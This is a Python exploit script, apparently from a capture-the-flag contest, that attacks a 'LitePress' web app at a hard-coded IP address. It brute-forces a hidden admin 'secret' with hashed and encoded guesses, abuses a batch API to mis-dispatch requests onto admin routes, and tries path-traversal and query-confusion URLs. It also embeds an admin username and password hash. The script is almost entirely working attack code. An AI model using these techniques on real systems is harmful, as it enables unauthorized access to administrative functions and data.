# -*- coding: utf-8 -*-
"""Attack the documented `secret` param on /admin/stats + mis-dispatch with controllable params."""
import hashlib, base64, json, time, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close", "Accept": "*/*"}
API = "/lp-json/lp/v2"
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"


def get(path, tries=3):
    for i in range(tries):
        try:
            return requests.get(BASE + path, headers=UA, timeout=25)
        except Exception:
            time.sleep(0.7 * (i + 1))
    return None


def post_batch(reqs, tries=3):
    for i in range(tries):
        try:
            return requests.post(BASE + API + "/batch", headers=UA, timeout=30,
                                 data=json.dumps({"requests": reqs}),
                                 )
        except Exception:
            time.sleep(0.7 * (i + 1))
    return None


def cands():
    seeds = ["litepress", "LitePress", "LITEPRESS", "litepress1.4.2", "1.4.2", "isctf", "ISCTF",
             "isctf2026", "ISCTF2026", "blueshark", "BLUESHARK", "blue_shark", "kivvs", "admin",
             USER, HASH, "7f59bf", "lp", "LP", "secret", "SECRET", "litepress-secret",
             "LitePress-Secret", "lp_secret", "admin_secret", "iscft", "isctf2026_litepress",
             "litepress_isctf2026", "LitePress@ISCTF", "isctf@litepress"]
    out = []
    for s in seeds:
        out += [s,
                hashlib.md5(s.encode()).hexdigest(),
                hashlib.sha1(s.encode()).hexdigest(),
                hashlib.sha256(s.encode()).hexdigest(),
                base64.b64encode(s.encode()).decode().rstrip("=")]
    # a few combos
    for a in (USER, "admin", "litepress"):
        for b in (HASH, "1.4.2", "isctf2026", "blueshark"):
            combo = a + b
            out += [combo, hashlib.md5(combo.encode()).hexdigest(),
                    hashlib.sha256(combo.encode()).hexdigest()]
    seen, res = set(), []
    for s in out:
        if s and s not in seen:
            seen.add(s); res.append(s)
    return res


print("=== A. direct GET /admin/stats?secret=<candidate>  (%d cands)" % len(cands()))
hits = []
for s in cands():
    r = get(API + "/admin/stats?secret=" + requests.utils.quote(s, safe=""))
    if r is None:
        continue
    if r.status_code != 403:
        hits.append((s, r.status_code, r.text[:300]))
        print("  HIT %-40r %s %s" % (s, r.status_code, r.text[:200]))
print("  direct hits:", len(hits))

print()
print("=== B. mis-dispatch: [bad, ping?secret=S, admin/options] -> slot1 body")
for s in ["", "1", "admin", "litepress", USER, HASH] + [h for h in hits[:3]]:
    reqs = [{"path": "bad"},
            {"path": API + "/ping?secret=" + requests.utils.quote(s, safe="")},
            {"path": API + "/admin/options"}]
    r = post_batch(reqs)
    if r is None:
        print("  conn fail"); continue
    try:
        j = r.json()
        line = " || ".join("%s:%s" % (x.get("status"), str(x.get("body"))[:70]) for x in j.get("responses", []))
    except Exception:
        line = r.text[:200]
    print("  secret=%-24r %s" % (s[:24], line))

print()
print("=== C. path/query confusion (query carrying an admin route)")
tests = [
    API + "/ping?/lp-json/lp/v2/admin/options",
    API + "/ping?path=/lp-json/lp/v2/admin/options",
    API + "/ping?x=/lp-json/lp/v2/admin/options",
    API + "/posts?/lp-json/lp/v2/admin/options",
    API + "/ping#/lp-json/lp/v2/admin/options",
    API + "/admin/options?/lp-json/lp/v2/ping",
    API + "/admin/options?path=/lp-json/lp/v2/ping",
    API + "/ping//admin/options",
    API + "/ping/../admin/options",
    API + "/admin/options/../ping",
]
for p in tests:
    r = get(p)
    if r is None:
        print("  %-55s conn fail" % p); continue
    body = r.text[:160].replace("\n", " ")
    print("  %-55s %s %s" % (p.replace(API, "~"), r.status_code, body))

print()
print("=== D. mis-dispatched public request carrying admin params in body")
for body in [{"secret": "1"}, {"secret": "admin"}, {"user_login": USER, "user_pass": "x"},
             {"debug": True}, {"internal": True}]:
    reqs = [{"path": "bad"},
            {"path": API + "/ping", "method": "POST", "body": body},
            {"path": API + "/admin/options"}]
    r = post_batch(reqs)
    if r is None:
        print("  conn fail"); continue
    try:
        j = r.json()
        print("  body=%-40s %s" % (json.dumps(body)[:40],
              " || ".join("%s:%s" % (x.get("status"), str(x.get("body"))[:60]) for x in j.get("responses", []))))
    except Exception:
        print("  ", r.text[:200])
